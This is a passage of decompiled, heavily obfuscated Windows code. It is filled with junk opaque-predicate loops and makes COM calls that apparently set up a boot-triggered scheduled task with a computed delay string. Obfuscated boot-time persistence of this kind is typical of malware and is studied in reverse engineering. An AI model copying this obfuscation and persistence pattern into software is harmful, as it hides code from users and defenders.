                          local_754 = (**(code **)(*local_240 + 0x78))(local_240,&local_1c0);
                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x2a07aefb;
                          local_384 = ((uVar9 * -0x7bfa7580 ^ uVar9 * -0x50f7f4eb >> 0xd) >> 0xe & 1
                                      ) == 0;
                          if (!(bool)local_384) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_380 = 0;
                          }
                          local_37c = (((uVar8 ^ (uint)&local_759) + 0xb0bf02b6 ^ 0x66daab77) *
                                       0x2d4e0800 >> 0x15 & 1) == 0;
                          if (!(bool)local_37c) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_378 = 0;
                          }
                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0xfd3ce1cb;
                          uVar12 = uVar9 + 0x66805c7e;
                          local_374 = (uVar12 + (uVar9 ^ uVar12) * 0x66805c7f >> 0x1a & 1) == 0;
                          if (!(bool)local_374) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_370 = 0;
                          }
                          if ((local_754 < 0) || (local_1c0 == (longlong *)0x0)) {
                            local_36c = (((uVar8 ^ (uint)&local_759) + 0xdb50b855 ^ 0xce3235f1) *
                                         0x15628da5 >> 0x16 & 1) == 0;
                            if (!(bool)local_36c) {
                              uVar9 = 0;
                              do {
                                uVar9 = uVar9 + 1;
                              } while (uVar9 < ((uint)&local_759 & 3) + 1);
                              local_368 = 0;
                            }
                            goto LAB_14006a70d;
                          }
                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x761224c7;
                          uVar12 = uVar9 + 0xce12a315;
                          local_364 = (uVar12 + (uVar9 ^ uVar12) * -0x31ed5ceb & 1) == 0;
                          if (!(bool)local_364) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_360 = 0;
                          }
                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x507461c2;
                          uVar12 = uVar9 + 0xc3bd58b0;
                          local_35c = (uVar12 + (uVar9 ^ uVar12) * -0x3c42a74f >> 0x12 & 1) == 0;
                          if (!(bool)local_35c) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_358 = 0;
                          }
                          (**(code **)(*local_1c0 + 0x90))(local_1c0,local_144 != 0);
                          FUN_14006af40((longlong *)&local_1c0);
                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0xe290afeb;
                          uVar12 = uVar9 + 0x1bc799dc;
                          local_354 = (uVar12 + (uVar9 ^ uVar12) * 0x1bc799dd >> 9 & 1) == 0;
                          if (!(bool)local_354) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_350 = 0;
                          }
                          local_754 = (**(code **)(*local_240 + 0x48))(local_240,&local_1d0);
                          local_34c = -1 < (int)(((uVar8 ^ (uint)&local_759) - 0x6a53da ^ 0x54f38801
                                                 ) * -0x5499dbd9);
                          if (!(bool)local_34c) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_348 = 0;
                          }
                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x4c352968;
                          uVar12 = uVar9 + 0x8949af81;
                          local_344 = (uVar12 + (uVar9 ^ uVar12) * -0x76b6507f >> 0x1d & 1) == 0;
                          if (!(bool)local_344) {
                            uVar9 = 0;
                            do {
                              uVar9 = uVar9 + 1;
                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                            local_340 = 0;
                          }
                          if (-1 < local_754) {
                            uVar9 = uVar8 ^ (uint)&local_759 ^ 0xfc8ebfd8;
                            uVar12 = uVar9 + 0x55bd4064;
                            local_33c = (uVar12 + (uVar9 ^ uVar12) * 0x55bd4065 >> 3 & 1) == 0;
                            if (!(bool)local_33c) {
                              uVar9 = 0;
                              do {
                                uVar9 = uVar9 + 1;
                              } while (uVar9 < ((uint)&local_759 & 3) + 1);
                              local_338 = 0;
                            }
                            if (local_1d0 != (longlong *)0x0) {
                              uVar9 = uVar8 ^ (uint)&local_759 ^ 0x5141f94b;
                              local_324 = ((uVar9 * 0x79539880 ^ uVar9 * 0x34f2a731 >> 0xd) >> 0x12
                                          & 1) == 0;
                              if (!(bool)local_324) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_320 = 0;
                              }
                              uVar9 = uVar8 ^ (uint)&local_759 ^ 0xaa3f8b6b;
                              local_31c = ((uVar9 * 0x6b809480 ^ uVar9 * -0x528fed7 >> 0xd) >> 8 & 1
                                          ) == 0;
                              if (!(bool)local_31c) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_318 = 0;
                              }
                              local_754 = (**(code **)(*local_1d0 + 0x50))(local_1d0,8,&local_1d8);
                              local_314 = (((uVar8 ^ (uint)&local_759) + 0x9a5deebe ^ 0x88469b9f) *
                                           -0x2456f800 >> 0x18 & 1) == 0;
                              if (!(bool)local_314) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_310 = 0;
                              }
                              local_30c = ((uVar8 ^ (uint)&local_759 ^ 0x7c8772eb) * -0x6f80c280 >>
                                           0x15 & 1) == 0;
                              if (!(bool)local_30c) {
                                uVar9 = 0;
                                do {
                                  uVar9 = uVar9 + 1;
                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                local_308 = 0;
                              }
                              FUN_14006af80((longlong *)&local_1d0);
                              if (-1 < local_754) {
                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x9e0295e0;
                                local_304 = ((uVar9 * -0x39dfec80 ^ uVar9 * -0x5073bfd9 >> 0xd) >>
                                             0x11 & 1) == 0;
                                if (!(bool)local_304) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_300 = 0;
                                }
                                local_2fc = (((uVar8 ^ (uint)&local_759) + 0x44876180 ^ 0x71ba9adc)
                                             * -0x10251800 >> 0x1e & 1) == 0;
                                if (!(bool)local_2fc) {
                                  uVar9 = 0;
                                  do {
                                    uVar9 = uVar9 + 1;
                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  local_2f8 = 0;
                                }
                                if (local_1d8 != (undefined8 *)0x0) {
                                  uVar9 = uVar8 ^ (uint)&local_759 ^ 0xafb2a4dd;
                                  uVar12 = uVar9 + 0x6903cdf4;
                                  local_2ec = (uVar12 + (uVar9 ^ uVar12) * 0x6903cdf5 >> 5 & 1) == 0
                                  ;
                                  if (!(bool)local_2ec) {
                                    uVar9 = 0;
                                    do {
                                      uVar9 = uVar9 + 1;
                                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                    local_2e8 = 0;
                                  }
                                  local_2e4 = (((uVar8 ^ (uint)&local_759) + 0x9411e59f ^ 0xaf585933
                                               ) * 0x4de56800 >> 0x1c & 1) == 0;
                                  if (!(bool)local_2e4) {
                                    uVar9 = 0;
                                    do {
                                      uVar9 = uVar9 + 1;
                                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                    local_2e0 = 0;
                                  }
                                  local_754 = (**(code **)*local_1d8)
                                                        (local_1d8,&DAT_1400a7044,&local_200);
                                  local_2dc = (((uVar8 ^ (uint)&local_759) + 0x2babb5e5 ^ 0xe301143)
                                               * -0x22dac800 >> 0xc & 1) == 0;
                                  if (!(bool)local_2dc) {
                                    uVar9 = 0;
                                    do {
                                      uVar9 = uVar9 + 1;
                                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                    local_2d8 = 0;
                                  }
                                  uVar9 = uVar8 ^ (uint)&local_759 ^ 0x74078017;
                                  uVar12 = uVar9 + 0x600bd82e;
                                  local_2d4 = (uVar12 + (uVar9 ^ uVar12) * 0x600bd82f >> 0x1c & 1)
                                              == 0;
                                  if (!(bool)local_2d4) {
                                    uVar9 = 0;
                                    do {
                                      uVar9 = uVar9 + 1;
                                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                    local_2d0 = 0;
                                  }
                                  uVar9 = uVar8 ^ (uint)&local_759 ^ 0xeca5aa8c;
                                  local_2cc = ((uVar9 * -0x486ee080 ^ uVar9 * 0x2b6f223f >> 0xd) >>
                                               0xd & 1) == 0;
                                  if (!(bool)local_2cc) {
                                    uVar9 = 0;
                                    do {
                                      uVar9 = uVar9 + 1;
                                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                    local_2c8 = 0;
                                  }
                                  if (-1 < local_754) {
                                    local_2c4 = ((uVar8 ^ (uint)&local_759 ^ 0x883228cd) *
                                                 0x720f6e80 >> 0x18 & 1) == 0;
                                    if (!(bool)local_2c4) {
                                      uVar9 = 0;
                                      do {
                                        uVar9 = uVar9 + 1;
                                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                      local_2c0 = 0;
                                    }
                                    if (local_200 != (longlong *)0x0) {
                                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0xdc6a3d7a;
                                      local_2bc = ((uVar9 * 0x4287a380 ^ uVar9 * 0x4850f47 >> 0xd)
                                                   >> 0x12 & 1) == 0;
                                      if (!(bool)local_2bc) {
                                        uVar9 = 0;
                                        do {
                                          uVar9 = uVar9 + 1;
                                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        local_2b8 = 0;
                                      }
                                      local_2b4 = ((uVar8 ^ (uint)&local_759 ^ 0x91e1df95) *
                                                   -0x61a53209 >> 0xf & 1) == 0;
                                      if (!(bool)local_2b4) {
                                        uVar9 = 0;
                                        do {
                                          uVar9 = uVar9 + 1;
                                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        local_2b0 = 0;
                                      }
                                      pWVar11 = (LPCWSTR)str_14006afc0() /* "BootTrigger" */;
                                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0xc500f14a;
                                      uVar12 = uVar9 + 0xd15e33b6;
                                      local_2ac = (uVar12 + (uVar9 ^ uVar12) * -0x2ea1cc49 >> 0x15 &
                                                  1) == 0;
                                      if (!(bool)local_2ac) {
                                        uVar9 = 0;
                                        do {
                                          uVar9 = uVar9 + 1;
                                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        local_2a8 = 0;
                                      }
                                      local_180 = FUN_14006ade0(DAT_1400ab4f0,pWVar11);
                                      local_2a4 = ((uVar8 ^ (uint)&local_759 ^ 0x4823ca8d) *
                                                   -0x17814780 >> 0x14 & 1) == 0;
                                      if (!(bool)local_2a4) {
                                        uVar9 = 0;
                                        do {
                                          uVar9 = uVar9 + 1;
                                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        local_2a0 = 0;
                                      }
                                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0x8245177b;
                                      local_29c = ((uVar9 * 0x702e0380 ^ uVar9 * 0xee05c07 >> 0xd)
                                                   >> 9 & 1) == 0;
                                      if (!(bool)local_29c) {
                                        uVar9 = 0;
                                        do {
                                          uVar9 = uVar9 + 1;
                                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        local_298 = 0;
                                      }
                                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0x7c80009b;
                                      local_294 = ((uVar9 * 0x27ff2f80 ^ uVar9 * -0x65b001a1 >> 0xd)
                                                   >> 0x11 & 1) == 0;
                                      if (!(bool)local_294) {
                                        uVar9 = 0;
                                        do {
                                          uVar9 = uVar9 + 1;
                                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        local_290 = 0;
                                      }
                                      local_28c = (((uVar8 ^ (uint)&local_759) + 0x5143a7ad ^
                                                   0x7046dc70) * 0x21057bdd >> 0x1a & 1) == 0;
                                      if (!(bool)local_28c) {
                                        uVar9 = 0;
                                        do {
                                          uVar9 = uVar9 + 1;
                                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        local_288 = 0;
                                      }
                                      if (local_180 != 0) {
                                        local_284 = (((uVar8 ^ (uint)&local_759) + 0x54a21ac7 ^
                                                     0x59473306) * 0x294e0800 >> 0x19 & 1) == 0;
                                        if (!(bool)local_284) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          local_280 = 0;
                                        }
                                        local_27c = (((uVar8 ^ (uint)&local_759) + 0x91310410 ^
                                                     0xb40ff422) * -0x87e6800 >> 0x18 & 1) == 0;
                                        if (!(bool)local_27c) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          local_278 = 0;
                                        }
                                        local_274 = (((uVar8 ^ (uint)&local_759) + 0x16539342 ^
                                                     0x1caa77c9) * -0x30dba800 >> 0x15 & 1) == 0;
                                        if (!(bool)local_274) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          local_270 = 0;
                                        }
                                        local_26c = (((uVar8 ^ (uint)&local_759) + 0x6cde6d5d ^
                                                     0xc04623d4) * -0x5367b177 >> 0x1c & 1) == 0;
                                        if (!(bool)local_26c) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          local_268 = 0;
                                        }
                                        uVar9 = ((uVar8 ^ (uint)&local_759) + 0xfef2060a ^
                                                0xb79045ec) * 0x496243e7;
                                        local_264 = (uVar9 >> 0x1a & 1) == 0;
                                        uVar9 = CONCAT31((uint3)(uVar9 >> 0x1d),local_264);
                                        if (!(bool)local_264) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          local_260 = 0;
                                          uVar9 = uVar8;
                                        }
                                        (**(code **)(*local_200 + 0x48))(local_200,local_180,uVar9);
                                        local_25c = (((uVar8 ^ (uint)&local_759) + 0x194c076e ^
                                                     0x5eca1965) * 0x47861e0b >> 0x18 & 1) == 0;
                                        if (!(bool)local_25c) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          local_258 = 0;
                                        }
                                        (*DAT_1400ab508)(local_180);
                                      }
                                      local_254 = (((uVar8 ^ (uint)&local_759) + 0xbe20e848 ^
                                                   0x8aada916) * 0x348d415f >> 0x15 & 1) == 0;
                                      if (!(bool)local_254) {
                                        uVar9 = 0;
                                        do {
                                          uVar9 = uVar9 + 1;
                                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        local_250 = 0;
                                      }
                                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0xbbf4c8e;
                                      uVar12 = uVar9 + 0xd67ad8e0;
                                      local_24c = (uVar12 + (uVar9 ^ uVar12) * -0x2985271f >> 0xd &
                                                  1) == 0;
                                      if (!(bool)local_24c) {
                                        uVar9 = 0;
                                        do {
                                          uVar9 = uVar9 + 1;
                                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                      }
                                      if (0 < (int)local_1b4) {
                                        if ((((uVar8 ^ (uint)&local_759) + 0x1e16dd6f ^ 0x90ea7455)
                                             * -0x1ab62800 >> 0x10 & 1) != 0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        uVar9 = uVar8 ^ (uint)&local_759 ^ 0xe6b02d53;
                                        if (((uVar9 * 0x389d6c80 ^ uVar9 * -0x318ec527 >> 0xd) >>
                                             0xf & 1) != 0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        FUN_140040280((undefined1 *)local_58,0,0x40);
                                        uVar9 = uVar8 ^ (uint)&local_759 ^ 0x8fb45817;
                                        uVar12 = uVar9 + 0x6c2209f0;
                                        if ((uVar12 + (uVar9 ^ uVar12) * 0x6c2209f1 >> 0x16 & 1) !=
                                            0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        if ((((uVar8 ^ (uint)&local_759) + 0x4825ee4 ^ 0xd05757c7) *
                                             -0x2b2af6dd >> 0x1c & 1) != 0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        local_58[0] = L'P';
                                        uVar9 = uVar8 ^ (uint)&local_759 ^ 0x6957ef0a;
                                        uVar12 = uVar9 + 0x75498c78;
                                        if ((uVar12 + (uVar9 ^ uVar12) * 0x75498c79 >> 0xd & 1) != 0
                                           ) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        if (((uVar8 ^ (uint)&local_759 ^ 0xab4004cf) * -0x68febc80
                                             >> 0x17 & 1) != 0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        if ((((uVar8 ^ (uint)&local_759) + 0x9dd28ede ^ 0xbba6a79a)
                                             * -0x5eb5d800 >> 0x1c & 1) != 0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        if ((((uVar8 ^ (uint)&local_759) + 0x3e8ec625 ^ 0xeee06f19)
                                             * 0x7549e800 >> 0xf & 1) != 0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        local_58[1] = 0x54;
                                        FUN_140040280((undefined1 *)local_138,0,0x20);
                                        uVar9 = uVar8 ^ (uint)&local_759 ^ 0x81acab4d;
                                        uVar12 = uVar9 + 0xfd20da35;
                                        if ((uVar12 + (uVar9 ^ uVar12) * -0x2df25cb >> 10 & 1) != 0)
                                        {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        if ((((uVar8 ^ (uint)&local_759) + 0x8a796074 ^ 0x648112c6)
                                             * -0x3c6a6800 >> 0xb & 1) != 0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        local_234 = local_1b4;
                                        uVar9 = uVar8 ^ (uint)&local_759 ^ 0x2f0eb38;
                                        uVar12 = uVar9 + 0xd3aa33da;
                                        if ((uVar12 + (uVar9 ^ uVar12) * -0x2c55cc25 >> 0x19 & 1) !=
                                            0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        local_748 = 0;
                                        while( true ) {
                                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x1299c0c;
                                          uVar12 = uVar9 + 0xb1ee5673;
                                          if ((uVar12 + (uVar9 ^ uVar12) * -0x4e11a98d >> 10 & 1) !=
                                              0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x2fcb9457;
                                          uVar12 = uVar9 + 0xa25f7399;
                                          if ((uVar12 + (uVar9 ^ uVar12) * -0x5da08c67 >> 2 & 1) !=
                                              0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          if (local_234 == 0 || 0xe < local_748) break;
                                          if ((((uVar8 ^ (uint)&local_759) + 0x57db07d2 ^ 0x4d309da)
                                               * 0x40704800 >> 0xf & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          uVar4 = (ushort)&local_759;
                                          uVar1 = (ushort)((ulonglong)local_234 % 10);
                                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0xebf366a3;
                                          uVar12 = uVar9 + 0x7cce7b7b;
                                          if ((uVar12 + (uVar9 ^ uVar12) * 0x7cce7b7b >> 10 & 1) !=
                                              0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          if ((((uVar8 ^ (uint)&local_759) + 0xd79ffd4d ^ 0x2105d174
                                               ) * -0x2e9e3800 >> 0x16 & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          sVar7 = (short)local_750;
                                          if (((uVar8 ^ (uint)&local_759 ^ 0x52c2d85c) * -0x5d871480
                                               >> 0x18 & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          uVar3 = (ushort)local_1ac ^ 0x39c7 ^
                                                  (ushort)local_1ac ^ 0xc638;
                                          uVar5 = (ushort)&local_759 ^ 0x97f8;
                                          uVar6 = (ushort)&local_759 ^ 0x6807;
                                          uVar5 = ((sVar7 + 0x6dbdU ^ 0xffff) & uVar5 |
                                                  sVar7 + 0x6dbdU & uVar6) ^
                                                  ((sVar7 + 0x6dbdU ^ 0xffff) & uVar5 |
                                                  sVar7 + 0x6dbdU & uVar6);
                                          if ((((uVar8 ^ (uint)&local_759) + 0xd54381ad ^ 0xc8215c62
                                               ) * 0x1d62ddcf >> 0x1d & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          uVar6 = (sVar7 + 0x651U ^ 0xffff) & sVar7 + 0x651U |
                                                  sVar7 + 0x651U & (sVar7 + 0x651U ^ 0xffff);
                                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x16bf43d2;
                                          if (((uVar9 * -0x5f03b880 ^ uVar9 * -0x30be0771 >> 0xd) >>
                                               10 & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x807db07f;
                                          uVar12 = uVar9 + 0x4f2c3b25;
                                          if ((uVar12 + (uVar9 ^ uVar12) * 0x4f2c3b25 & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          uVar2 = uVar6 + 0x942e;
                                          if ((((uVar8 ^ (uint)&local_759) + 0xca2771b4 ^ 0xf8d25c92
                                               ) * -0x5696c800 >> 0x1d & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          local_138[local_748] =
                                               ((((uVar4 ^ 0x1630) & 0xffcf | uVar4 & 0x30) ^
                                                ((uVar1 ^ 0xffff) & (uVar4 ^ 0x1630) | uVar1 & uVar4
                                                )) + (((((sVar7 + 0x8697U ^ 0xffff) &
                                                         sVar7 + 0x8697U |
                                                        sVar7 + 0x8697U & (sVar7 + 0x8697U ^ 0xffff)
                                                        ) ^ 0xffff) & 0xeae4 ^ 0xffff) & 0xeae4)) -
                                               ((((uVar3 & 0x2d87 | uVar3 ^ 0x2d87) ^ 0xffff) +
                                                (((-(0x4473 - uVar5) ^ 0xffff | uVar5 ^ 0xffff) ^
                                                 0xffff) &
                                                ((ushort)&local_759 ^ 0x67e7 |
                                                (ushort)&local_759 ^ 0x9818))) -
                                               ((uVar2 ^ uVar6 ^ 0xffff) & uVar2));
                                          local_234 = local_234 / 10;
                                          local_748 = local_748 + 1;
                                        }
                                        uVar9 = uVar8 ^ (uint)&local_759 ^ 0xe75bca34;
                                        uVar12 = uVar9 + 0x1e5bf33b;
                                        if ((uVar12 + (uVar9 ^ uVar12) * 0x1e5bf33b >> 0x19 & 1) !=
                                            0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        local_74c = 0;
                                        while( true ) {
                                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x343c10b2;
                                          if (((uVar9 * -0x22c32f80 ^ uVar9 * -0x6845865f >> 0xd) >>
                                               0xe & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          if ((((uVar8 ^ (uint)&local_759) + 0xa6156360 ^ 0x14715752
                                               ) * -0x4d9bcbcd >> 0x1b & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x25d7c90e;
                                          uVar12 = uVar9 + 0xef60f64f;
                                          if ((uVar12 + (uVar9 ^ uVar12) * -0x109f09b1 >> 0x1a & 1)
                                              != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0xfeb0ab4a;
                                          uVar12 = uVar9 + 0xdebfe300;
                                          if ((uVar12 + (uVar9 ^ uVar12) * -0x21401cff >> 3 & 1) !=
                                              0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          if (local_748 / 2 <= local_74c) break;
                                          if ((((uVar8 ^ (uint)&local_759) + 0x3570b7f7 ^ 0xc195962)
                                               * 0x4f74a800 >> 0x1e & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          if ((((uVar8 ^ (uint)&local_759) + 0xc9fbbc73 ^ 0xad6d9c98
                                               ) * 0x649620eb >> 0x16 & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          local_204 = local_138[local_74c];
                                          if ((((uVar8 ^ (uint)&local_759) + 0xd2ac2a90 ^ 0x17c92651
                                               ) * 0x28660800 >> 0xb & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0xd1b464e3;
                                          uVar12 = uVar9 + 0x7021e99b;
                                          if ((uVar12 + (uVar9 ^ uVar12) * 0x7021e99b >> 3 & 1) != 0
                                             ) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          local_138[local_74c] =
                                               local_138[(local_748 + -1) - local_74c];
                                          if ((((uVar8 ^ (uint)&local_759) + 0x1af066d8 ^ 0x8bc9eacd
                                               ) * -0x6ec673eb >> 0x1a & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          if (((uVar8 ^ (uint)&local_759 ^ 0xd2ec716c) * -0x23409631
                                               >> 0xd & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0xb34179ed;
                                          if (((uVar9 * -0x465d4f80 ^ uVar9 * -0x788cba9f >> 0xd) >>
                                               10 & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          local_138[(local_748 + -1) - local_74c] = local_204;
                                          if (((uVar8 ^ (uint)&local_759 ^ 0xad34ce3a) * 0x299b1b80
                                               >> 0x15 & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          if (((uVar8 ^ (uint)&local_759 ^ 0xeb54330c) * 0x414a07b
                                               >> 0x10 & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          local_74c = local_74c + 1;
                                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x23fccd43;
                                          uVar12 = uVar9 + 0xe70daa2a;
                                          if ((uVar12 + (uVar9 ^ uVar12) * -0x18f255d5 & 1) != 0) {
